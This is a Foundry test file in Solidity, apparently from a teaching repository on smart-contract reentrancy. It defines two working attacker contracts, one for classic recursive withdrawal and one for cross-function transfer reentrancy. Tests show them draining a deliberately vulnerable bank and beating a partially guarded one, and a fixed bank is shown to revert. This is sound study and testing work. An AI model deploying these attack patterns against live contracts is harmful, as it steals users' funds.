// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {VulnerableBank} from "../../src/01-reentrancy/VulnerableBank.sol";
import {PartiallyGuardedBank} from "../../src/01-reentrancy/PartiallyGuardedBank.sol";
import {FixedBank} from "../../src/01-reentrancy/FixedBank.sol";

interface IBank {
    function deposit() external payable;
    function withdrawAll() external;
    function transfer(address to, uint256 amount) external;
    function balances(address) external view returns (uint256);
}

/// @notice Classic reentrancy: re-enter withdrawAll() from receive() until the bank is empty.
contract RecursiveWithdrawAttacker {
    IBank public immutable bank;
    uint256 public stake;

    constructor(IBank bank_) {
        bank = bank_;
    }

    function attack() external payable {
        stake = msg.value;
        bank.deposit{value: msg.value}();
        bank.withdrawAll();
    }

    receive() external payable {
        // Our balance in the bank has NOT been zeroed yet, so withdrawAll() pays us again.
        if (address(bank).balance >= stake) bank.withdrawAll();
    }
}

/// @notice Cross-function reentrancy: while withdrawAll() is paying us, move the
///         not-yet-debited balance to an accomplice via transfer().
contract CrossFunctionAttacker {
    IBank public immutable bank;
    address public immutable accomplice;

    constructor(IBank bank_, address accomplice_) {
        bank = bank_;
        accomplice = accomplice_;
    }

    function attack() external payable {
        bank.deposit{value: msg.value}();
        bank.withdrawAll();
    }

    receive() external payable {
        // withdrawAll() is locked, but transfer() is not - and it reads the stale balance.
        bank.transfer(accomplice, bank.balances(address(this)));
    }
}

contract ReentrancyTest is Test {
    address internal alice = makeAddr("alice");
    address internal bob = makeAddr("bob");
    address internal accomplice = makeAddr("accomplice");

    function _seed(IBank bank) internal {
        vm.deal(alice, 10 ether);
        vm.deal(bob, 10 ether);
        vm.prank(alice);
        bank.deposit{value: 10 ether}();
        vm.prank(bob);
        bank.deposit{value: 10 ether}();
    }

    // ---------------------------------------------------------------- vulnerable

    function test_exploit_classicReentrancy_drainsBank() public {
        IBank bank = IBank(address(new VulnerableBank()));
        _seed(bank);
        RecursiveWithdrawAttacker attacker = new RecursiveWithdrawAttacker(bank);

        attacker.attack{value: 1 ether}();

        // Attacker put in 1 ETH and walked away with all 21 ETH; honest users are wiped out.
        assertEq(address(attacker).balance, 21 ether, "attacker drained bank");
        assertEq(address(bank).balance, 0, "bank empty");
        assertEq(bank.balances(alice), 10 ether, "alice's ledger entry is now unbacked");
    }

    function test_exploit_crossFunction_beatsPartialGuard() public {
        IBank bank = IBank(address(new PartiallyGuardedBank()));
        _seed(bank);
        CrossFunctionAttacker attacker = new CrossFunctionAttacker(bank, accomplice);

        attacker.attack{value: 5 ether}();
        vm.prank(accomplice);
        bank.withdrawAll();

        // 5 ETH in, 10 ETH out: the same deposit was withdrawn AND transferred.
        assertEq(address(attacker).balance + accomplice.balance, 10 ether, "doubled deposit");
        assertEq(address(bank).balance, 15 ether, "bank now insolvent (owes 20)");
    }

    // ---------------------------------------------------------------- fixed

    function test_fix_classicReentrancy_reverts() public {
        IBank bank = IBank(address(new FixedBank()));
        _seed(bank);
        RecursiveWithdrawAttacker attacker = new RecursiveWithdrawAttacker(bank);

        // The re-entrant withdrawAll() hits the lock -> receive() reverts -> payout fails.
        vm.expectRevert(FixedBank.TransferFailed.selector);
        attacker.attack{value: 1 ether}();
        assertEq(address(bank).balance, 20 ether);
    }

    function test_fix_crossFunction_reverts() public {
        IBank bank = IBank(address(new FixedBank()));
        _seed(bank);
        CrossFunctionAttacker attacker = new CrossFunctionAttacker(bank, accomplice);

        vm.expectRevert(FixedBank.TransferFailed.selector);
        attacker.attack{value: 5 ether}();
        assertEq(bank.balances(accomplice), 0);
    }

    function test_fix_honestUsersUnaffected() public {
        FixedBank bank = new FixedBank();
        _seed(IBank(address(bank)));
        vm.prank(alice);
        bank.withdrawAll();
        assertEq(alice.balance, 10 ether);
        assertEq(address(bank).balance, 10 ether);
    }
}
